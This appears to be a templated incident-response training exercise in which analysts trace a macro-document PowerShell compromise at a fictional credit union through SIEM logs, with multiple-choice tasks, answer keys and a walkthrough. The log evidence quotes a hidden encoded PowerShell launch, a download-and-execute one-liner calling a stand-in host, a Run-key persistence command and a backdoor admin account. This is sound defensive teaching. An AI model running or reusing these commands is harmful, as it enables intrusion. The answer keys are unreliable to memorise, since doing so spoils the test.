# 3. Windows, EDR & PowerShell Investigation: Suspicious PowerShell on WS-FIN-097

Code: `win-ps@1/20251/2` · template win-ps@1 · variant runkey · self-check: passed

The SIEM correlated a new admin account with a service install on SRV-FS-04. Brightwater Credit Union runs SCCM and nightly backups that generate a lot of admin noise.

## Exhibit A: SIEM: Windows events from workstations and servers (times UTC)

```text
 1  time                 host        channel     EventID  user          detail
 2  -------------------  ----------  ----------  -------  ------------  -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
 3  2025-02-05 14:26:34  WS-FIN-097  Security    4688     ben.adeyemi   New process: Teams.exe | Parent: explorer.exe
 4  2025-02-05 14:27:47  WS-IT-097   Security    4720     helpdesk.ops  Account created: zoe.castillo
 5  2025-02-05 14:53:26  SRV-FS-04   Security    4624     svc_web       Logon type 3 | Source: SRV-APP-03
 6  2025-02-05 14:59:22  WS-FIN-097  Security    4688     ben.adeyemi   New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n Invoice_0412.docm
 7  2025-02-05 15:00:11  WS-FIN-097  Security    4688     ben.adeyemi   New process: powershell.exe | Parent: WINWORD.EXE | Cmd: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...
 8  2025-02-05 15:00:15  WS-FIN-097  PowerShell  4104     ben.adeyemi   ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://statics-host.test/s.ps1')
 9  2025-02-05 15:01:38  WS-FIN-097  Sysmon      13       ben.adeyemi   Registry value set: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncHelper = powershell.exe -w hidden -f C:\Users\Public\upd.ps1
10  2025-02-05 15:02:45  WS-FIN-097  Security    4720     ben.adeyemi   Account created: backup_adm
11  2025-02-05 15:02:51  WS-FIN-097  Security    4732     ben.adeyemi   Member added: backup_adm | Group: Administrators
12  2025-02-05 15:05:37  SRV-FS-04   Security    4624     ben.adeyemi   Logon type 3 | Source: 172.16.8.90 (WS-FIN-097)
13  2025-02-05 15:05:37  SRV-FS-04   Security    4672     ben.adeyemi   Special privileges assigned to new logon
14  2025-02-05 15:05:42  SRV-FS-04   System      7045     SYSTEM        Service installed: svcupd | Path: C:\Windows\Temp\svcupd.exe | Start: demand
15  2025-02-05 15:11:24  SRV-FS-04   Security    4624     svc_sql       Logon type 3 | Source: SRV-APP-02
16  2025-02-05 15:12:56  SRV-FS-04   Security    4624     svc_backup    Logon type 3 | Source: SRV-BKP-01
17  2025-02-05 15:37:28  SRV-FS-04   Security    4624     svc_sql       Logon type 3 | Source: SRV-APP-01
18  2025-02-05 15:47:38  WS-FIN-097  Security    4624     ben.adeyemi   Logon type 2 | Source: local console
```

## Exhibit B: Known administrative activity this week

```text
 1  Activity      Details
 2  ------------  -------------------------------------------------------------------------------------
 3  SCCM client   Runs C:\Windows\CCM\SystemTemp\inventory.ps1 as SYSTEM every hour on all workstations
 4  Backups       svc_backup logs on to file and app servers from SRV-BKP-01 (type 3)
 5  Service desk  REQ-11464: create account zoe.castillo (new starter), requested by HR
```

## Task 1 (single, 1 pt, Encoded PowerShell)

Which event in Exhibit A shows the malicious code first executing?

- Line 7: PowerShell started by Word
- Line 6: Word opening a macro-enabled .docm file
- Line 14: service installed on SRV-FS-04
- Line 9: Run key value set

**Key:** Line 7: PowerShell started by Word

**Why:** A new process has been created (4688) shows powershell.exe with -nop -w hidden -enc started by WINWORD.EXE. Office spawning hidden, encoded PowerShell is the classic macro execution chain; the 4104 script block that follows shows the download.

**Per option / row:**
- Line 7: PowerShell started by Word: Correct: an Office application spawning hidden, encoded PowerShell is the malicious execution.
- Line 6: Word opening a macro-enabled .docm file: Opening the document is user activity; the malicious code runs in the PowerShell child process.
- Line 14: service installed on SRV-FS-04: The service install happens later, on the second host.
- Line 9: Run key value set: This is persistence created after execution, not the initial execution.

**Hints:** 1) Look at the Parent field of each process creation. 2) Which PowerShell command line is hidden and encoded?

**Takeaway:** Office parent + powershell -enc -w hidden = malicious execution.

Evidence: A:7,8

## Task 2 (multi, 1 pt, Persistence mechanisms)

Which TWO events establish persistence for the attacker? Select 2.

- 4720 on WS-IT-097: Account created: zoe.castillo
- 4720 on WS-FIN-097: Account created: backup_adm
- 13 on WS-FIN-097: Registry value set: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncHelper = powershell.exe -w hidden -f C:\Users\Public\upd.ps1
- 4672 on SRV-FS-04: Special privileges assigned to new logon
- 4624 on SRV-FS-04: Logon type 3

**Key:** 13 on WS-FIN-097: Registry value set: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncHelper = powershell.exe -w hidden -f C:\Users\Public\upd.ps1, 4720 on WS-FIN-097: Account created: backup_adm

**Why:** The attacker left two ways back in: a Run key value (Sysmon 13) that relaunches upd.ps1, and a new local account (4720) placed in Administrators (4732). Both must be removed during eradication.

**Per option / row:**
- 4720 on WS-IT-097: Account created: zoe.castillo: zoe.castillo was created by the service desk under REQ-11464 (Exhibit B), a legitimate new starter.
- 4720 on WS-FIN-097: Account created: backup_adm: Correct: backup_adm was created by the compromised user and added to Administrators, a backdoor account.
- 13 on WS-FIN-097: Registry value set: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SyncHelper = powershell.exe -w hidden -f C:\Users\Public\upd.ps1: Correct: a Run key that relaunches the downloaded script survives reboots.
- 4672 on SRV-FS-04: Special privileges assigned to new logon: 4672 marks a privileged logon session; it creates nothing that survives a reboot.
- 4624 on SRV-FS-04: Logon type 3: A network logon is lateral movement, not persistence on the workstation.

**Hints:** 1) Which events create something that survives a reboot or logoff? 2) Check Exhibit B before calling an account creation malicious.

**Takeaway:** Expect more than one persistence mechanism; find them all before recovery.

Evidence: A:9,10,11

## Task 3 (single, 1 pt, Extracting IOCs)

Which network indicator should be blocked at the proxy, based on the decoded script block?

- SRV-BKP-01
- update.example.com
- SRV-FS-04
- statics-host.test

**Key:** statics-host.test

**Why:** Event 4104 (script block logging) records the decoded PowerShell: it calls DownloadString on http://statics-host.test/s.ps1. That domain is the payload source and the indicator to block and hunt for.

**Per option / row:**
- SRV-BKP-01: SRV-BKP-01 is the backup server, used for documented nightly logons.
- update.example.com: This domain does not appear in any event; it is a generic update host.
- SRV-FS-04: SRV-FS-04 is the internal server the attacker moved to, not the download source.
- statics-host.test: Correct: the 4104 script block downloads s.ps1 from statics-host.test.

**Hints:** 1) Find the PowerShell 4104 event. 2) What URL does DownloadString fetch?

**Takeaway:** 4104 shows what encoded PowerShell actually did.

Evidence: A:8

## Task 4 (single, 1 pt, Lateral movement)

Where and how did the attacker move laterally?

- WS-FIN-097, via a local console logon
- SRV-FS-04, via the svc_backup network logon
- SRV-FS-04, via a network logon and a new service
- No lateral movement occurred; all activity is on one host

**Key:** SRV-FS-04, via a network logon and a new service

**Why:** On SRV-FS-04, a logon type 3 from 172.16.8.90 by ben.adeyemi gets special privileges (4672), and seconds later 7045 installs svcupd.exe from a temp folder. Remote service creation after an admin network logon is a classic lateral movement pattern.

**Per option / row:**
- WS-FIN-097, via a local console logon: A type 2 console logon is the user at their own desk, not movement to another host.
- SRV-FS-04, via the svc_backup network logon: svc_backup logons come from SRV-BKP-01 and are documented nightly backups.
- SRV-FS-04, via a network logon and a new service: Correct: a type 3 logon from WS-FIN-097 with special privileges, then 7045 installing svcupd from C:\Windows\Temp.
- No lateral movement occurred; all activity is on one host: Events on SRV-FS-04 show a privileged network logon from the compromised workstation followed by a service install.

**Hints:** 1) Filter Exhibit A for SRV-FS-04. 2) Which logon is followed by a service install?

**Takeaway:** Type 3 admin logon followed by 7045 on the same host = remote execution.

Evidence: A:12,13,14

## Walkthrough

1. Find the parent-child anomaly first: WINWORD.EXE spawning hidden, encoded PowerShell.
2. Read the 4104 script block: it downloads from statics-host.test.
3. List persistence: the autostart entry plus the new admin account.
4. Follow ben.adeyemi to SRV-FS-04: type 3 logon, 4672, then 7045.
5. Check Exhibit B before escalating SCCM scripts, backup logons or ticketed accounts: they are false positives.
